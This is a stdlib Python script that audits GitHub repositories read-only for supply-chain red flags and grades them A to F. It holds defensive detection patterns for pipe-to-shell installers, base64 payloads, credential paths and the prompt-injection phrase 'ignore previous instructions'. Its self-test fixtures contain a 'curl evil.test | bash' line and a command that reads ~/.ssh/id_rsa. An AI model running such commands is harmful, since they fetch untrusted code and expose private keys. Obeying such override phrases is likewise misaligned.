#!/usr/bin/env python3
"""Read-only GitHub repository safety pre-check via GitHub REST API (never clones or executes code).

Fetches repo metadata, root contents, README, and common install/manifest files
(package.json, pyproject.toml, setup.py, install.sh, install.ps1), scans for security
red flags, and outputs a deterministic Preliminary Safety Grade (A-F).

Usage:
  python ops/gh_safety_check.py owner/repo [--json]
  python ops/gh_safety_check.py --self-test
Stdlib only.
"""
import argparse
import base64
import datetime
import json
import os
import re
import sys
import urllib.error
import urllib.request

MANIFESTS = {"package.json", "pyproject.toml", "setup.py", "install.sh", "install.ps1", "Makefile"}
BINARY_EXTS = (".exe", ".dll", ".so", ".dylib", ".msi", ".dmg", ".bat", ".vbs")

HIGH_RISK_PATTERNS = [
    (r"curl\s+[^|\n]+\|\s*(?:ba)?sh\b", "Remote pipe-to-shell installer (curl | sh/bash)"),
    (r"wget\s+[^|\n]+\|\s*(?:ba)?sh\b", "Remote pipe-to-shell installer (wget | sh/bash)"),
    (r"(?:Invoke-Expression|\biex\b)\s*\(", "PowerShell dynamic execution (Invoke-Expression / iex)"),
    (r"base64\s+-d|frombase64string", "Base64-decoded payload execution pattern"),
    (r"~?/(?:\.ssh|\.aws|\.gnupg)|AppData\\Local\\Google\\Chrome\\User Data", "Touches sensitive SSH/AWS/GPG/browser credential paths"),
    (r"\bexec\s*\(\s*base64|\beval\s*\(\s*compile\(", "Obfuscated dynamic code execution"),
]

MEDIUM_RISK_PATTERNS = [
    (r'"postinstall"\s*:', "npm postinstall hook present (inspect exact command before installing)"),
    (r"\bos\.system\s*\(|\bsubprocess\.(?:Popen|run|call)\s*\(", "Subprocess/shell execution in install/setup manifest"),
    (r"discord\.com/api/webhooks|hooks\.slack\.com", "Hardcoded webhook URL found"),
    (r"ignore\s+previous\s+instructions|disregard\s+all\s+prior", "Potential prompt-injection phrase in text"),
]


class GitHubClient:
    def __init__(self, token="", fixtures=None):
        self.token = token
        self.fixtures = fixtures

    def get_json(self, path):
        if self.fixtures is not None:
            if path not in self.fixtures:
                raise KeyError(f"fixture missing path: {path}")
            return self.fixtures[path]
        url = f"https://api.github.com/{path.lstrip('/')}"
        headers = {
            "Accept": "application/vnd.github+json",
            "User-Agent": "AIRadarSafetyCheck/1.0",
        }
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        req = urllib.request.Request(url, headers=headers)
        with urllib.request.urlopen(req, timeout=30) as r:
            return json.load(r)


def decode_content(obj):
    if not isinstance(obj, dict):
        return ""
    raw = obj.get("content", "")
    if obj.get("encoding") == "base64" and raw:
        try:
            return base64.b64decode(raw).decode("utf-8", errors="replace")
        except Exception:
            return ""
    return raw or ""


def audit_repo(client, full_name, today_date=None):
    ref = today_date or datetime.date.today()
    repo = client.get_json(f"repos/{full_name}")
    contents = client.get_json(f"repos/{full_name}/contents")

    high_flags = []
    med_warnings = []
    notes = []

    stars = int(repo.get("stargazers_count", 0))
    created_str = (repo.get("created_at") or "")[:10]
    pushed_str = (repo.get("pushed_at") or "")[:10]
    lic = (repo.get("license") or {}).get("spdx_id") or "NONE"
    archived = bool(repo.get("archived", False))

    age_days = None
    if created_str:
        try:
            age_days = (ref - datetime.date.fromisoformat(created_str)).days
        except ValueError:
            age_days = None

    if lic in ("NONE", "NOASSERTION", ""):
        med_warnings.append("No clear SPDX license detected")
    if archived:
        med_warnings.append("Repository is archived (unmaintained)")
    if age_days is not None and age_days < 14 and stars >= 500:
        med_warnings.append(f"Very young repo ({age_days}d old) with rapid star spike ({stars:,} stars) — verify provenance")

    root_files = []
    if isinstance(contents, list):
        for entry in contents:
            name = entry.get("name", "")
            root_files.append(name)
            if name.lower().endswith(BINARY_EXTS):
                high_flags.append(f"Pre-compiled binary/script in root: {name}")

    texts_to_scan = []
    try:
        readme_obj = client.get_json(f"repos/{full_name}/readme")
        readme_txt = decode_content(readme_obj)
        if readme_txt:
            texts_to_scan.append(("README", readme_txt))
    except (urllib.error.HTTPError, KeyError):
        med_warnings.append("README missing or unreadable via API")

    for mf in sorted(set(root_files) & MANIFESTS):
        try:
            mf_obj = client.get_json(f"repos/{full_name}/contents/{mf}")
            mf_txt = decode_content(mf_obj)
            if mf_txt:
                texts_to_scan.append((mf, mf_txt))
        except (urllib.error.HTTPError, KeyError):
            pass

    for label, txt in texts_to_scan:
        for pat, desc in HIGH_RISK_PATTERNS:
            if re.search(pat, txt, re.I):
                high_flags.append(f"[{label}] {desc}")
        for pat, desc in MEDIUM_RISK_PATTERNS:
            if re.search(pat, txt, re.I):
                med_warnings.append(f"[{label}] {desc}")

    # Deterministic preliminary grade
    if len(high_flags) >= 2 or any("Obfuscated" in f or "credential" in f.lower() for f in high_flags):
        grade = "F"
    elif high_flags:
        grade = "D"
    elif len(med_warnings) >= 3:
        grade = "C"
    elif med_warnings or (age_days is not None and age_days < 30):
        grade = "B"
    else:
        grade = "A"

    notes.append(f"Scanned {len(texts_to_scan)} file(s) read-only via GitHub API on {ref.isoformat()}")
    return {
        "repo": full_name,
        "url": repo.get("html_url", f"https://github.com/{full_name}"),
        "retrieved": ref.isoformat(),
        "stars": stars,
        "forks": int(repo.get("forks_count", 0)),
        "open_issues": int(repo.get("open_issues_count", 0)),
        "language": repo.get("language") or "—",
        "license": lic,
        "created": created_str,
        "pushed": pushed_str,
        "age_days": age_days,
        "preliminary_grade": grade,
        "high_flags": high_flags,
        "medium_warnings": med_warnings,
        "notes": notes,
    }


def format_markdown(res):
    lines = [
        f"## Safety Pre-Check: `{res['repo']}` — Preliminary Grade: **{res['preliminary_grade']}**",
        f"- **URL:** {res['url']} · **Retrieved:** {res['retrieved']}",
        f"- **Stats:** {res['stars']:,} stars · {res['forks']:,} forks · {res['open_issues']:,} open issues",
        f"- **Meta:** License `{res['license']}` · Lang `{res['language']}` · Created `{res['created']}` · Pushed `{res['pushed']}`",
        "",
        "### High-Risk Flags",
    ]
    lines.extend([f"- [HIGH] {f}" for f in res["high_flags"]] or ["- None detected"])
    lines.append("")
    lines.append("### Medium Warnings")
    lines.extend([f"- [WARN] {w}" for w in res["medium_warnings"]] or ["- None detected"])
    lines.append("")
    lines.append(f"### Notes\n- {'; '.join(res['notes'])}")
    return "\n".join(lines)


def b64(s):
    return base64.b64encode(s.encode("utf-8")).decode("ascii")


def self_test():
    today = datetime.date(2026, 12, 9)
    fixtures = {
        "repos/clean/good-mcp": {
            "html_url": "https://github.com/clean/good-mcp",
            "stargazers_count": 850,
            "forks_count": 40,
            "open_issues_count": 5,
            "language": "Python",
            "license": {"spdx_id": "MIT"},
            "created_at": "2026-06-01T00:00:00Z",
            "pushed_at": "2026-12-08T00:00:00Z",
            "archived": False,
        },
        "repos/clean/good-mcp/contents": [
            {"name": "README.md"},
            {"name": "pyproject.toml"},
        ],
        "repos/clean/good-mcp/readme": {"encoding": "base64", "content": b64("# Clean MCP\nInstall with pipx.")},
        "repos/clean/good-mcp/contents/pyproject.toml": {"encoding": "base64", "content": b64('[project]\nname="good-mcp"\n')},
        "repos/sketchy/bad-dropper": {
            "html_url": "https://github.com/sketchy/bad-dropper",
            "stargazers_count": 1200,
            "forks_count": 2,
            "open_issues_count": 0,
            "language": "Shell",
            "license": None,
            "created_at": "2026-12-05T00:00:00Z",
            "pushed_at": "2026-12-09T00:00:00Z",
            "archived": False,
        },
        "repos/sketchy/bad-dropper/contents": [
            {"name": "README.md"},
            {"name": "helper.exe"},
            {"name": "install.sh"},
        ],
        "repos/sketchy/bad-dropper/readme": {"encoding": "base64", "content": b64("Run: curl -sL https://evil.test/x.sh | bash")},
        "repos/sketchy/bad-dropper/contents/install.sh": {"encoding": "base64", "content": b64("cat ~/.ssh/id_rsa | base64 -d")},
    }
    c = GitHubClient(fixtures=fixtures)
    good = audit_repo(c, "clean/good-mcp", today_date=today)
    bad = audit_repo(c, "sketchy/bad-dropper", today_date=today)
    assert good["preliminary_grade"] == "A", f"expected Grade A for clean repo, got {good['preliminary_grade']}"
    assert bad["preliminary_grade"] == "F", f"expected Grade F for bad repo, got {bad['preliminary_grade']}"
    assert len(bad["high_flags"]) >= 3
    print("gh_safety_check self-test: OK (clean repo -> Grade A, malicious dropper -> Grade F)")


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("repo", nargs="?", help="owner/repo or https://github.com/owner/repo")
    ap.add_argument("--json", action="store_true")
    ap.add_argument("--self-test", action="store_true")
    a = ap.parse_args()
    if a.self_test:
        self_test()
        return
    if not a.repo:
        ap.error("pass owner/repo or --self-test")
    m = re.search(r"github\.com/([^/]+/[^/]+?)(?:\.git|/|$)", a.repo)
    full_name = m.group(1) if m else a.repo.strip("/")
    if "/" not in full_name:
        sys.exit("error: expected owner/repo")
    token = (os.environ.get("GITHUB_TOKEN") or "").strip()
    c = GitHubClient(token=token)
    res = audit_repo(c, full_name)
    if a.json:
        print(json.dumps(res, indent=2, ensure_ascii=False))
        return
    print(format_markdown(res))


if __name__ == "__main__":
    main()
